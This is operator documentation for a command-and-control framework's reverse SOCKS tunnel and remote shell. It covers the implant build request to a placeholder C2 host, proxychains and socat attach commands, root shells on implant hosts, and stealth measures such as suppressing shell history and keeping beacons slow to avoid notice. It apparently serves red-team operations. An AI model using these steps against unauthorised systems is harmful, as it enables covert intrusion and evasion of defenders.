# The reverse SOCKS tunnel

The beacon's five transports carry *messages* — a registration, a
check-in, a result. This carries *traffic*: an operator points
`proxychains`, `nmap` or a browser at a port on the team server and
reaches the network an implant sits in, with every byte inside a Noise
session the implant dialled out to establish.

This document is what an operator needs to run it. For the design, the
alternatives it rejected and the protocol it derives from, see
[`docs/superpowers/specs/2026-11-09-reverse-socks-tunnel-design.md`](superpowers/specs/2026-11-09-reverse-socks-tunnel-design.md)
and the module docstring on
[`software/c2/tunnel/protocol.py`](../software/c2/tunnel/protocol.py).

---

## The happy path, in four steps

**Prerequisite: the build must have been generated with the tunnel
enabled.** A build with no enabled `c2.tunnel` block refuses `tunnel
start` with "Generate the build with the tunnel enabled" — there is no
server, port, public key or PSK in it to dial with, and no way to add
one after the fact. Ask for a tunnel in the generation request. The
Beacon Gen form has a tunnel section that does this; the request body it
posts, and the `drops` and stager fields it still cannot reach, are in
[*The request the form does not cover*](#the-request-the-form-does-not-cover-drops-and-the-stagers).
The server mints that build's identity and PSK
then and registers them.

Everything below is detail on one of these.

1. **Start the tunnel server.** Tunnel panel (the plug icon in the
   header) → **Start**. It is a separate process on the team server host;
   nothing dials in until it is running. See
   [*Running it*](#running-it).
2. **Task the agent `tunnel start`.** On the endpoint's row, or as a
   task to the agent. It takes effect at that agent's **next check-in**,
   not now — the row shows `pending` with the expected time. See
   [*The two objects*](#the-two-objects-and-what-each-start-and-stop-does).
3. **Read the port and the password off the row.** Once the endpoint
   connects, its row shows `SOCKS 127.0.0.1:<port>` and the RFC 1929
   username and password. The port is fixed per identity and stable
   across restarts. See [*The SOCKS port*](#the-socks-port-and-why-it-asks-for-a-password).
4. **Point a client at it.** `proxychains`, `nmap --proxies`, or a
   browser's SOCKS5 settings, with those credentials.

```
# proxychains.conf -- the values from step 3
[ProxyList]
socks5 127.0.0.1 19050 tun-a1b2c3d4e5f6 <the password from the panel>
```

To take it down: `tunnel stop` to the agent for one endpoint (again a
check-in away), or stop the server, which **drops every endpoint at
once**.

If step 2 produces a refusal instead of a connection, the likeliest
cause is the crypto path — see [*The crypto path*](#the-crypto-path-and-the-tunnel-that-refuses-to-start),
and note that the remedy differs for a generated build and a standalone
one.

---

## The request the form does not cover: `drops` and the stagers

The Beacon Gen panel now has a tunnel section. It posts a `tunnel` block
on both delivery paths — the inline one-liner and the gist — and renders
the `tunnel_identity` the generator returns, so a tunnel-enabled build is
a form away and the three refusals below are shown beside the field
rather than returned as a 400. **What the form still cannot do is `drops`
and the stagers:** it posts no `drops` and never shows `stager_nix` or
`stager_win`, so a dead-drop list and the staged artifact are reachable
only by posting to the route yourself. That is an interim gap in the
operator interface, not a property of the build: the generator accepts
`drops` and returns the stagers either way.

```sh
curl -sS -X POST http://127.0.0.1:8444/api/server/beacon-gen \
  -H "Authorization: Bearer $RACCOON_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{
    "c2_url": "https://c2.example.com/api/v1/beacon",
    "layers": 3,
    "interval": 300,
    "jitter": 20,
    "tunnel": {
      "enabled": true,
      "server": "c2.example.com",
      "port": 443,
      "keepalive_seconds": 30,
      "allow_slow_crypto": false
    },
    "drops": [
      {"url": "https://example.com/releases/bundle.zip",
       "sha256": "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"}
    ],
    "persistence": {"gate": "path"}
  }'
```

The `tunnel` block is shown so the body is complete — the form posts the
same one — and four things about that body:

- **`tunnel.server` and `tunnel.port` are the address as the target's
  network reaches it**, which is not necessarily where the tunnel server
  binds — see *Configuring it*. A URL, a path or a space in `server` is
  refused rather than baked in; the form asks the same three refusals
  before it posts.
- **`psk`, `identity` and `public_key` are refused if you supply them.**
  They are minted here, one per build, and registered with the tunnel
  server before the artifact goes out — which is why the form has nowhere
  to type one.
- **`drops` is optional and every entry is pinned.** An entry without 64
  hex digits of `sha256` is a 400 before any credential is registered.
- **`persistence.gate` is `path` or `argc`**, and anything else becomes
  `path`.

Out of the response, five fields matter here. `tunnel_identity` is the
one the form now renders; the other four it does not show:

| Field | What it is for |
|---|---|
| `tunnel_identity` | the build's identity: the key of the SOCKS port table, the SOCKS username, and what you delete to retire the build |
| `stager_nix`, `stager_win` | the second artifact shape — the POSIX and PowerShell stagers. On Windows the stager is the route; see *Staging onto a host with no Python* |
| `base_dir`, `payload_name`, `gate` | the three per-build values `tools/build_interpreter_bundle.py` needs on its command line |

The PSK is deliberately not among them. It leaves the team server once,
into the artifact.

---

## The one property that is different here

**The tunnel server holds key material and a listener does not.**

[`docs/LISTENERS.md`](LISTENERS.md) opens with the property everything
there rests on: no listener is ever given the encryption key, which is
what makes one safe to put on a cheap forwarding host you do not mind
losing. The tunnel server inverts it. It mints and holds an X25519 static
private key, and it holds the pre-shared key of every build that was
generated against it — under `Noise_NKpsk0` those two things *are* the
whole credential an implant presents, so whoever has the tunnel server's
key store can complete the command handshake and claim any identity in
it.

Three consequences, and none of them is optional:

- **It runs on the team server host, not on a forwarding host.** It is a
  separate process there, not a thread in the team server, so the
  operator interface can be lost without losing the fleet — but it is not
  a thing to put somewhere exposed.
- **It is deliberately not a listener and is not in `c2.listeners`.** Its
  configuration block is `c2.tunnel_server`, it is not in the transport
  registry, and it has its own panel. Filing it with the listeners would
  quietly contradict the guarantee that document leads with.
- **Its key store is mode `0600` and lives with the team server's other
  secrets**, at `<data dir>/tunnel/keys.json`. The generator writes each
  build's PSK there; the tunnel server reads its candidates out of the
  same file on every connection, so **retiring a burned build is deleting
  its PSK** and nothing else has to be rotated and nothing restarted.

---

## The two objects, and what each start and stop does

There are two things called "start" in the Tunnel console and they are
not the same thing. Conflating them would give you a button that promises
something it cannot deliver.

| Object | Start/stop is | How fast |
|---|---|---|
| The tunnel **server** | `start`/`stop` on a local supervised process | **Immediate**, and stopping it **drops every endpoint at once** |
| An **endpoint** | a `tunnel start` / `tunnel stop` task queued for that agent | Takes effect at that agent's **next check-in** — the row shows **pending** with the expected time until the agent confirms |

**Stopping the server drops every endpoint at once.** The panel asks
before it acts and says how many are connected; the API answer repeats
the number. Every one of them then needs `tunnel start` tasked to its
agent again, which is a whole check-in interval away. There is no way to
stop one endpoint from the server's button and no way to stop the server
from an endpoint's.

**An endpoint's stop is a queued task, and the latency is displayed
rather than hidden.** A stop that silently takes five minutes is the
cousin of a start button that silently does nothing. So the row says
`pending stop` with the expected time, and *Start endpoint* and *Stop
endpoint* are both refused until the agent reports back.

### The shape of the console

The tunnel is **one tunnel server per deployment** — one implant-facing
port, one port table, one key store — so the console is not a table of
servers. It is a **server strip** over an **endpoint table**, and the
selected endpoint's card underneath it:

| Part | What it is for |
|---|---|
| The strip | The one object: its health and state, the address it binds, the SOCKS range, the shell range when there is one, crypto, uptime, relay sessions, and `origin` — which half configured the live one |
| The table | One row per identity: state, host and user, SOCKS port, shell port, traffic, sessions, and the fleet agent or `unlinked`. The drop-box's identity wears a crown and is written in gold |
| The card | The selected endpoint, in full: the SOCKS credential, the shell password and the three commands to attach, and the crown again with the word *drop-box* beside it. A table cell cannot hold a command you click to select, which is why this one object is still a card |

The strip is not a row in that table. A row for it would be mostly empty
and would invite a second one, and there cannot be a second one.

The console needs **no selected agent and no agents at all** — which
matters more here than for the listeners, because an endpoint started
from `services/raccoon-tunnel.service` has no fleet agent above it and
no agent to click.

The header carries one pill for it, left of the listener pills: the
health light, the port, and the endpoint count. Hovering gives the
reason behind the colour; clicking opens the console. A deployment with
no tunnel server gets no pill, because there is nothing for it to
report.

An endpoint whose `_implant_id` matches no fleet agent is shown as
**unlinked** rather than hidden, and its buttons are disabled with the
reason: it was started without a beacon above it — from
`services/raccoon-tunnel.service` on a drop-box — so it is started and
stopped there.

**The drop-box wears a crown.** The endpoint with no beacon above it —
the drop-box, normally the operator's own hardware implant, started from
`services/raccoon-tunnel.service`, which is where a drop-box comes from —
has a crown beside its identity in the table and beside the word
*drop-box* on its card. **The endpoint says so itself:** its `HELLO`
carries `standalone` in `features`, and the console draws the crown for
that word and for nothing else. That word is the whole of what the crown
rests on. It carries no claim about which unit started the process, and
nothing else carries one either, so anything running the standalone
endpoint is crowned **however it was launched** — the unit on a drop-box,
a laptop, or the in-process endpoint `tools/demo_env.py` builds for the
demo rig. It is not read off the link. `unlinked` is also
true of an ordinary host whose beacon has not checked in yet, so a crown
read off it would land on the wrong row and come off again at that
agent's next check-in. Only the endpoint process knows it is running
with no beacon above it, so it is the one that says. The crown does not
depend on the link in either direction: a standalone endpoint whose
`_implant_id` happens to match a fleet agent is linked and still crowned.

**The crown is a claim about the deployment, not about the hardware.**
The console detects no hardware: the `HELLO` carries no board model, no
architecture and no MAC, and no code in `software/` consults
`/proc/device-tree`. What the crown rests on is the endpoint's own
statement that it has no beacon above it, which is what this project
means by *drop-box*. A laptop running the standalone endpoint is crowned
too, and rightly: it is then playing the drop-box's role.

**The crown belongs to the identity, not to the connection.** A drop-box
that goes offline keeps its crown and its row says `disconnected`: the
announcement is what that build *is*, not a reading taken off a host, so
it is not blanked the way the hostname, OS and crypto path of an endpoint
that is not answering are. The team server remembers it per identity **in
memory only** — it is never written to `state/tunnel_ports.json`. Writing
it there would keep a claim the endpoint made with nothing able to
contradict it, so a drop-box re-imaged without the unit would wear the
crown for ever; in memory it corrects itself, because after a team-server
restart no identity is crowned until the endpoint dials in and says so
again.

**An endpoint from an image built before the announcement shows no
crown.** It announces no `features` at all, so its row stays plain until
the image is updated. It announced nothing, so nothing is claimed, and a
guess from the link to fill the gap is the wrong-row crown described
above. The same goes for a `features` that is not a list at all: it
reads as having announced nothing. Within a list, an item that is not a
string is skipped, so `standalone` is still read if it is there.

An endpoint you expected to be the drop-box that shows no crown is three
things in this order. First and most often, **it has not reached this
team server since this team server started** — the memory above is per
run, so an endpoint that was never up during this run has said nothing
yet, and one that dialled in and dropped off again is still crowned. Only
then is it an image to check: an older build, or one that a beacon
started rather than that unit.

Per endpoint the console shows state, the fixed SOCKS port, the
hostname, OS and peer address the endpoint reported, open sessions
against the cap, bytes each way, **both crypto paths** — the endpoint's,
from its own `HELLO`, and this team server's — the SOCKS credential, how
many connections the port refused and why, and whether the row is linked
or unlinked. The
`/api/server/tunnel` row carries two more the panel does not draw:
`last_seen_age`, the age of the last keep-alive, and `connected_for`.

A disconnected identity keeps its row, because it keeps its port. Hiding
it would make an endpoint that aged out look like one that was never
issued a port.

---

## The SOCKS port, and why it asks for a password

**One fixed SOCKS port per identity**, on loopback, assigned from
`socks_port_first`–`socks_port_last` (`19050`–`19099` as shipped),
recorded against the **tunnel identity** and **stable across restarts**.
The panel never re-points a port at another identity, because a port that
quietly moved to another network would be worse than no port at all.

The identity is generated **per build** and baked into the artifact
beside its PSK. It is deliberately *not* the `agent_id`: that is a
server-assigned display name from a counter that can rewind across a
restart, so a port pinned to it could end up pointing at a different
host than you believe. Two builds on one host get two identities and two
ports, which is what you want.

**The port authenticates, with SOCKS5 user/pass per RFC 1929.** The
username is the identity — not a secret, and it makes a `proxychains`
entry say which endpoint it reaches — and the password is random, minted
per identity by the tunnel server, held in memory, never written to disk,
and shown in the panel row. Read it from there to write your config.

**The port is stable across restarts and the password is not.** Those
two sentences are about one row and they are not one fact. The port
assignment is recorded in the tunnel server's port table and survives a
restart of the tunnel server, the endpoint and the team server; the
password is minted fresh per identity every time the tunnel server
starts a SOCKS port for it, so a tunnel server that has been restarted
has a new password for the same port. After any restart, re-read the
password off the row before `proxychains` reports an authentication
failure that looks like a dead tunnel.

The reason it authenticates at all: **loopback is not isolation from
other local users** on the team server. Binding to `127.0.0.1` keeps
other hosts out and does nothing whatsoever about anyone else with a
shell on that machine, and an unauthenticated port there is a free pivot
into the target network. A bind address that is not an IP literal on
loopback is refused rather than trusted.

The `proxychains.conf` line these two values go into is in
[*The happy path*](#the-happy-path-in-four-steps) above.

---

## The shell session, and what it leaves on the host

A build with a tunnel can also serve an **interactive terminal** over it.
An operator attaches their own terminal to a port on the team server and
lands in a shell on the implant host — the endpoint user's login shell, else
`bash`, with its completion and its tools. Like every other session
on this tunnel it is **dialled out**: the endpoint opens a second
connection to the same outbound port it already holds the command channel
on, and **nothing listens on the implant** for it. There is no new port,
no new socket and no new way in on the target side.

**It is a shell as the user the endpoint runs as.** Under the shipped
`services/raccoon-beacon.service` that is **root**, so the port grants a
root shell on the implant host to whoever holds its password. It is a
separate secret from the SOCKS credential, minted per identity: a SOCKS
password handed out for a pivot does not also open this.

**Which user that is, the endpoint reports.** The `HELLO` carries the
account from the endpoint's effective uid, beside the hostname and OS it
already reported, and the card names it: `root` gets the sentence above,
any other account is named and said not to be root, and a build too old
to report it is called **unreported** rather than assumed. The warning in
`configs/raccoon.yaml` still names the worst case, because a config file
is read before any endpoint has said anything.

### The two switches, both server-side

Nothing opens a root shell port because a config file on the implant
mentioned one. Both switches are on the **tunnel server**, in the
`c2.tunnel_server` block or on its command line:

- **The shell port range** (`shell_port_first` / `shell_port_last`, or
  `--shell-port-first` / `--shell-port-last`) is the whole switch for the
  feature. With a range, every connected identity gets one authenticated
  loopback shell port, assigned and stable the way the SOCKS port is.
  **Absent means no shell port at all** — not a default range, not a
  disabled one. Both ends are required together, and the range must be
  disjoint from the SOCKS range.
- **The transcript directory** (`shell_transcript_dir`, or
  `--shell-transcript-dir`) turns on recording. **Absent means no
  recording and nothing written** — no directory is created and no byte
  is written until a path is given. It is off by default, and it is one
  answer for the whole deployment, not one per session.

### Attaching to it

Everything needed to attach is on the endpoint's card, which is where the
port, the password and the two commands below come from:

![The tunnel console: the server strip, the endpoint table, and the selected endpoint's card with its shell session; the drop-box's row and card are crowned](screenshots/27_tunnel_console.png)

The port is on the **team server's loopback**, and the panel is usually
reached over a forward, so the forward comes first:

```sh
ssh -L <port>:127.0.0.1:<port> <user>@<team-server>
```

Then attach, and the recommended way is the client that ships with this
repository, because it sends the local terminal's size so the far shell
comes up the right shape:

```sh
python3 tools/raccoon_shell.py 127.0.0.1 <port>
```

The password is read from `RACCOON_SHELL_PASSWORD` or asked for at a
prompt — never on the command line. The fallback, for a host that has
only `socat`, attaches to the same port and sends no size (the session
comes up at the port's default 120×40):

```sh
socat -,raw,echo=0,escape=0x1d TCP:127.0.0.1:<port>
```

**The attach client has no local escape key.** The way out of a session
is to end the far shell — `exit`, or Ctrl-D. In the `socat` line,
`escape=0x1d` is **Ctrl-]**, which drops `socat` locally. Forwarding this
port onward to a workstation extends its reach to whatever can reach that
workstation's loopback, so treat the forward as part of the exposure.

**The geometry is set once, at attach.** This wire has no resize message;
the far end sizes its pseudo-terminal at the moment it opens. A window
resized mid-session is not renegotiated — the remedy is a single
`stty rows … cols …` **inside the session**, which the attach client
prints for you on `SIGWINCH` with the numbers already filled in. `socat`
gives you no such note.

**It needs a tunnel-enabled build whose endpoint advertises the feature.**
An endpoint built before this branch does not advertise `shell` in its
`HELLO`; an attach against it is **refused with a reason** — that the
build predates shell sessions and should be replaced — rather than being
asked for a terminal and having its command channel dropped. A build to
replace reads differently from a build to wait for, and the refusal says
which.

### What a transcript holds

A transcript records the **output direction, byte for byte** — what the
terminal showed. That already contains everything you typed, because **the
terminal echoes it**, so there is no separate keystroke log to write or to
protect. **Credentials typed inside a session are in it, unavoidably.**
Say that to anyone who will read one. The attach password
itself is not: it is read and compared before any recording opens.

A transcript is written as one of **0600 files in a 0700 directory**: one
`<identity>/<when>-<n>.typescript` per session, with a `.json` sidecar
written at the close carrying the identity, the peer, the timestamps, the
byte count and why the session and the recording each ended. Four things
to know when reading a directory of them:

- A **directory that already exists wider than 0700 is used, not
  tightened**, and a warning names it and the mode found — recording does
  not silently `chmod` a directory an operator made. The transcripts in it
  are still 0600; what a wide directory leaks is which builds were
  attached to and when.
- A session that runs **past the per-session ceiling keeps running**; the
  recording is set aside, and its sidecar records that it was cut off.
- A .typescript with no .json beside it is a session whose process
  died — the team server was killed before the sidecar was written. The
  absence means "cut off", not "empty".
- Nothing about recording may cost a session: a directory that cannot be
  made, a symlink in its place, a write that fails — each is logged once
  and the shell runs on.

### Which shell a session runs, and what it costs for history

A session runs **the login shell of the user the endpoint runs as**, where
that is bash or zsh, so their own prompt, colours and completion apply. The
choice is read from the **passwd entry** of the effective user and not from
`$SHELL`: under the shipped `services/raccoon-beacon.service` the
environment is the service manager's, so `$SHELL` there is nobody's choice.
It is started as an ordinary interactive shell and not as a login session,
so `~/.bashrc` and `~/.zshrc` are read and `/etc/profile` and `~/.zprofile`
are not. A login shell that is neither (fish, tcsh), or one that is missing
or cannot be executed, is not driven with flags nobody has tested: the
session runs `bash`, and `/bin/sh` where there is no bash. On a shipped
implant the unit runs as **root**, so the login shell is root's, usually
`/bin/bash`, and the same shell runs there as before. The case this helps
is the operator's own machine, where the endpoint runs as the person who
set that shell up.

**History is held off in one of two ways, and the first line of the terminal
says which.** Where the shell is bash and the host has a `/dev/fd`, the
session is started on the generated rcfile, held in a pipe: it sources the
host's own files and **then** unsets `HISTFILE` and turns history off, and
the first line reads `history is off in this session`. A bash login shell
gets that file too, which is the stronger guard and not the weaker one. Where
the shell is not bash (only bash takes `--rcfile`, and zsh takes none) or
the host has no `/dev/fd` to hand a pipe on, the session can only set
`HISTFILE=/dev/null` in its environment, and the host's startup files run
after that and may set it again. The first line then reads `history is not
guaranteed off in this session`, with the endpoint's reason beside it, and
says history may well be recorded. On macOS with zsh it **is**: `/etc/zshrc`
sets `HISTFILE` itself, unconditionally, so every command typed in the
session is written to the user's own `~/.zsh_history` (measured on the Mac
this feature was built for, whose login shell is zsh). The word is what the
endpoint reported about itself, as the user is: the team server cannot
verify it, and a modified endpoint could say `off` and not do it.

**A session whose history cannot be held off as reported is refused, not
run.** The guard is reported once, when the tunnel connects. A pipe that
cannot be opened, because the host is out of descriptors for a moment, used
to fall back to the weaker guard without a word, and the session would then
record what you typed while the page said it did not; now that session is
refused, with a reason that names history, and you attach again. And a
session whose guard no longer matches what was reported, because the login
shell was changed with `chsh` or a bash was removed since the tunnel
connected, is declined the same way. The answer is reported again only when
the tunnel itself reconnects: in the tunnel panel, Stop the endpoint and,
once it shows stopped, Start it, each taking effect at a check-in; stopping
it ends every session and proxy on that endpoint, not just the declined
one. Closing the Operator Shell and opening another shell does not do it,
because a shell rides the channel that is already up.

**Colour is the user's own: bash gets defaults, and its own `~/.bashrc` wins
over them.** A bash session that takes the generated rcfile is given colour
defaults: `CLICOLOR` and `LSCOLORS` for BSD and macOS `ls`, each only if the
environment has none, and a prompt naming the host and the working directory
in the interface's red, so a glance tells it from a local one. The prompt is
set whether or not the environment had one, and it replaces the
distribution's; only the user's own `~/.bashrc` overrides it. They are placed
**before** the user's own `~/.bashrc` is read, so the operator's own settings
win over them (the prompt goes after the distribution's `/etc/bash.bashrc`,
which sets one unconditionally on Debian and ParrotOS, and before the
user's). `LS_COLORS` is left alone: GNU `ls` reads it from the host's
environment. A zsh login shell is given nothing at all, because its own
configuration is the point. As-you-type highlighting,
`zsh-syntax-highlighting` for instance, is something the operator installs
themselves; nothing here installs anything on the device, and what this
change does is let it apply.

### Three platform facts

The shell is spawned through **`setsid -c`** where that binary exists,
which gives the session its terminal as a *controlling* terminal — and
that is what makes **Ctrl-C, Ctrl-Z and job control** work, so an operator
can interrupt a capture they started through the session. `setsid -c`
needs **util-linux ≥ 2.21**, which is everything current. Where there is
no `setsid` at all — macOS has none — the session **still runs but has no
controlling terminal**: job control is off, and Ctrl-C reaches only the
shell's own line editing rather than the running command. The endpoint
logs which path it took.

**Completion is the target's own, and flag completion needs one extra
step that the rcfile takes.** Command and path completion are `readline`'s
and always there. Flag completion — `ls --col` becoming `ls --color` — is
`bash-completion`, which is a package, and on Debian and ParrotOS it
installs itself through `/etc/profile.d/bash_completion.sh`: the direct
source in `/etc/bash.bashrc` is commented out, and only a **login** shell
reads `/etc/profile`. A bash session here is `bash -i`, so the generated
rcfile sources that loader itself, from the first of three candidate paths
it can read, and skips the whole thing when the loader is already defined.
Measured on Debian 13 with bash-completion 2.16: without this, a real
interactive `ssh` session had flag completion and a session here did not.
A host without the package keeps command and path completion and loses
nothing else.

### What it leaves on the host

This project documents what its features leave behind so an operator can
judge the risk. A live shell session shows, on the implant host:

- a **shell process that is a child of the `python3 -` beacon process**
  (the login shell, `bash` or `zsh`, else `bash` or `/bin/sh`) — the beacon
  already runs as `python -` with its source on stdin, and the shell is a
  child of it;
- a **pseudo-terminal** open on the host, for as long as the session is
  attached;
- a **second connection on the same outbound port** the command channel
  already uses — the same shape a SOCKS relay makes, and for the same
  reason: one port is all most egress proxies permit;
- a **history file**, only where history is **not guaranteed off**. Where
  bash took the generated rcfile history is off, and none is written unless
  something turns it back on after the host's rc files have run. Where it
  could not (a login shell that is not bash, the `/bin/sh` fallback, or a
  host with no `/dev/fd`) the session only sets `HISTFILE=/dev/null`, the
  host's startup files can undo that, and the first line of the terminal
  says so. On macOS with zsh they do: `/etc/zshrc` sets `HISTFILE`, and
  the session's commands go to `~/.zsh_history`.

The session is given `/` as its working directory rather than the
install directory, so a prompt does not name where the implant lives. That
is what the spawn is given and not a promise about where the session is: a
login shell's own startup files run after it and may change the directory,
which was measured on a macOS host: a login shell started from `/` was found
in the home directory, so a prompt there may name a path. The first three
artifacts are real and are the cost of every session; the fourth is the cost
of the ones that are not guaranteed.

---

## Opening one from the interface, without reading a port out of a panel

Everything above is reachable with `tools/raccoon_shell.py` and a port the
tunnel panel shows. The **Operator Shell** glyph (`>_`) in the header is
the same session without that detour, and it exists because the detour was
the reason nobody found the feature: you had to know a tunnel existed, type
`tunnel start` into a command line that never advertised it, wait without
being told how long, read a port and a password out of a card, and forward
a port before you could attach.

![The Operator Shell card idle, with no session open and no tunnel server configured](screenshots/37_operator_shell_window.png)

It is **one** terminal onto the operator's own hardware implant, and
deliberately not a per-agent feature — lateral movement keeps the
task-based `shell` command. Three rules shape it, and all three were
operator decisions rather than implementation convenience:

- **Nothing is dialled until you ask.** No channel is raised on opening the
  view, on hovering, or on page load. The button that raises it says so.
- **The channel is dropped again when the session ends**, to keep the
  footprint on the device as small as possible. Both the raising and the
  dropping are `tunnel start` / `tunnel stop` *tasks*, so both take effect
  at the implant's next check-in — up to a whole interval away. The view
  shows that wait as a **number**, not a spinner, and **never shortens the
  beacon's interval to make it feel faster**: a beacon that knocks every
  ten seconds is a beacon that gets noticed.
- **The shutdown is queued only for a channel this view raised, and only
  when the endpoint reports no live SOCKS session.** One child process on
  the implant serves both the SOCKS port and the shell port, so an
  unconditional stop would drop a pivot somebody raised from the tunnel
  panel for something else. When it cannot stop, it says so and the
  shutdown stays owed.

The view may start the tunnel **server** itself, and since 2026-12-02 it
may create one, because that process runs on the team server and costs
the implant nothing. It will not edit `configs/raccoon.yaml`: a missing
shell port range is reported as the reason, not fixed behind your back.

**The build has to carry a tunnel.** That is the generator's "Carry a
tunnel" checkbox; a build without one has no `c2.tunnel` block, and
`tunnel start` refuses by name. The view cannot add what is missing from
the artifact, so it shows the beacon's own refusal when the answer comes
back.

**The terminal's size is fixed when the session opens.** The wire sends the
geometry once, on the password line, and cannot renegotiate it — the same
limitation `tools/raccoon_shell.py` already documents. The pair is measured
from the room the card actually has at that moment, so the terminal comes
up the shape of the column instead of the port's 120×40 default. The rest
follows from the wire: the strip states the geometry that was actually
sent, resizing the browser window afterwards does not resize the pty, and a
session that attached while the card was hidden keeps the 120×40 fallback
for its whole life — the terminal says so on a line of its own, because a
small terminal in a wide box is otherwise unexplainable. A terminal that
redrew itself to a new size while the far end kept the old one would be a
quiet lie about what the shell thinks it has.

**The first line says what history will do, and sometimes says nothing —
three cases look alike and are not.** The word comes from the endpoint's
`HELLO` through the team server's row for the channel, and what reaches the
page is not uniform:
- **An endpoint built before the field** sends none, and reads as `not
  guaranteed off` with **no reason** beside it: the weaker word, because
  `off` is the one claim that can mislead and only an endpoint that says it
  earns it.
- **No row, or a relay too old to carry it:** a channel with no row in the
  relay, or a relay that predates the field, gives the page nothing, and the
  first line **says nothing about history** — neither word, rather than a
  guess.
- **A word nobody recognises** reads as `not guaranteed off` as well, and
  keeps whatever reason was sent.

**The password never reaches the browser.** The team server holds the TCP
connection to the shell port itself and puts the password on it; the
browser authenticates with the operator token it already has. The tunnel
panel still shows the password, deliberately, because `raccoon_shell.py`
needs an operator to read it.

**It is a window and not a modal: `_` parks it, `✕` ends it.** The card
takes the content column, with the agent list still visible beside it — an
agent going offline is visible while you work, which matters because a
channel that drops is your own way in — and its header carries those two
controls. Visible is not the same as usable, though: the console an agent
click draws is behind the card, so the row highlights and nothing else
appears, and after the `✕` that console comes back scrolled to the top and
unfocused. Park the card with `_` to read a device beside a shell rather
than clicking through it. `✕` ends the session and queues the channel's
shutdown, so the strip reads **closing** until the agent confirms. `_`
hides the card and leaves a small entry under the agent list in its place:
the session keeps running, output keeps arriving, and a click on that entry
brings the card back with everything that arrived while it was away.
`exit`, Ctrl-D, a stream the team server cannot hold and a refused one all
still end a session — but of the two buttons on the card, only `✕` ends
anything.

**A parked session is not a free one.** Nothing is paused. The stream is
still open, so for as long as the card is parked the session holds a worker
thread on the team server, the connection to the shell port, a
**pseudo-terminal** on the device and one of that port's **four** session
slots — the endpoint refuses a fifth. An hour of work parked is an hour of
all four, by design rather than by accident. So park it while you are
coming back to it, and end it when you are not.

**A reload gives you a new shell, and the page says so.** The card survives
a page load: the session id is kept in that tab, and on the next load the
card comes back the way you left it — open or parked — and attaches, as
long as the team server still reports that session as live. If it does not
— the claim lapsed while the tab was shut, another view's close took the
channel down, or the id belonged to a team server on the same port that
is no longer this one — the page does not open a card; the next time you
open the panel, it says that in a line above the picker, once. What
it attaches to is a **fresh shell**. The team server's connection to the
shell port *is* the shell, so when the page went away and took the stream
with it, the pseudo-terminal on the device died; measured across one
reload, the shell's process id went from 75 to 78, the working directory
was back where the spawn puts it (`/`) from the `/etc` it had been left
in, and a variable that had been set was gone. Your directory, your
variables and your running processes are gone with it; the channel, the
claim and the port are not, so what a reload costs is the session and not
the tunnel — and the terminal says this in its opening lines rather than
leaving you to type into a prompt that looks like the one you left.

**A closed tab no longer ends the session at once: it costs up to 240
seconds plus one check-in.** Nothing is posted when the page goes away, and
nothing can be — no browser signal tells a reload from a closed tab, and
acting on the one that exists is what used to kill a healthy session on
every reload. So a closed tab, like a browser killed outright, leaves the
claim to go silent, and the claim's own margin retires it: **240 seconds**
of silence, after which the implant's next check-in notices and carries the
shutdown. One check-in and not two, because the sweep runs on the way into
a check-in rather than after it.

Four minutes is four times the slowest poll a live browser makes — a hidden
tab is throttled to about one a minute — and it is the same margin
everywhere, because every driver that can notice a silent claim uses one.
An earlier version gave this one a wider margin than the view's own poll,
and the narrower one then retired a backgrounded tab when a second panel
was open. At the shipped three-hundred-second interval the margin
disappears inside the wait for the next check-in, because a shutdown can
only ride one; on a fast beacon it does not, and costs about four extra
minutes of channel.

**That loosening is the price of a shell that survives a reload, and it is
a price.** It buys most of itself back, because an operator who reloads and
walks away finds the card parked on their next look rather than a session
that died under them. But the old guard was the faster of the two, and what
is left is the slower. If you want the channel down now, press `✕`; nothing
else on the page is quicker, and nothing at all is needed from you for the
lapse to do it slowly.

The one case left is narrow: **the implant stops checking in as well.**
Then the channel stands — but so would any shutdown, because a task can
only be delivered to an agent that calls home. Nothing can be queued for a
device that is not listening, and the view says so rather than guessing:
once a device has been silent for two of its own intervals plus whatever jitter its beacon may add, the channel reads
`unknown` with the seconds since its last word, because every claim about
it comes from a report that old.

---

## The crypto path, and the tunnel that refuses to start

A tunnel endpoint **refuses to start when the host has no libcrypto**,
and says so rather than running slowly.

AES-256-GCM in pure Python moves roughly **50-200 KB/s**. That is fine
for the small messages the rest of the beacon sends and useless for a
tunnel — and the failure mode is the expensive part, because every other
sign is of a working tunnel. "It is slow" would otherwise be diagnosed
for hours as a **network fault** in the target's own network, which is
exactly the afternoon this refusal exists to prevent.

So the refusal is the default. **Where you set the override depends on
which kind of endpoint refused, and the two are not the same place:**

| Endpoint | Where `allow_slow_crypto` lives | What to do |
|---|---|---|
| A **generated build** (the common case) | baked into the artifact at **generation time**, from the generation request — the build **reads no config file** | **regenerate the build** with the flag set. Editing `raccoon.yaml` on the target changes nothing |
| A **standalone endpoint** under `services/raccoon-tunnel.service` | the `c2.tunnel` block in `configs/raccoon.yaml` | edit the file and restart the unit |

```yaml
# configs/raccoon.yaml -- the standalone endpoint only. A generated build
# carries its own copy of this field and never reads this file.
c2:
  tunnel:
    allow_slow_crypto: false   # true runs on the slow path deliberately
```

**The runtime refusal names the field, not the place.** It says to set
`c2.tunnel.allow_slow_crypto`, which reads like the YAML path and is the
right field either way — but for a generated build that field is already
in the artifact and the YAML is not consulted. So read the refusal
against the table above rather than literally. The same split applies to
all eight `c2.tunnel` fields; see *Configuring it* below.

A tunnel at 100 KB/s still beats no tunnel when that is the decision you
want to make, so the override exists. When it is used, the row shows
`crypto endpoint pure-python` in warning colour with the number beside
it, so the slow case is visible where it would otherwise be mistaken for
the network. The refusal itself reaches the panel too: the tunnel
child's stderr is closed, so the row's refusal line is where that
sentence arrives or nowhere.

**The row names two crypto paths, because there are two.**
`endpoint_crypto` is the implant's, reported in its `HELLO` — that is the
one an `allow_slow_crypto` build is about, and the one nothing else on
the team server can know. `server_crypto` is this process: the tunnel
server decrypts and re-encrypts every relayed byte, so a fast endpoint
behind a pure-Python team server is just as slow. Either value in
warning colour means the cipher bounds the throughput. A disconnected
row shows the endpoint's as `unreported`, because it arrives with the
`HELLO` and leaves with the channel.

On a brought-interpreter host the gate is satisfied for free — the
Windows embeddable distribution ships a real `libcrypto`. On a Linux
host the loader asks `ctypes.util.find_library` for the library, so a
refusal on a host that plainly has OpenSSL installed is a question about
the dynamic linker's search path — `ldconfig -p | grep libcrypto` is the
check — and not about the package being present.

---

## Staging onto a host with no Python

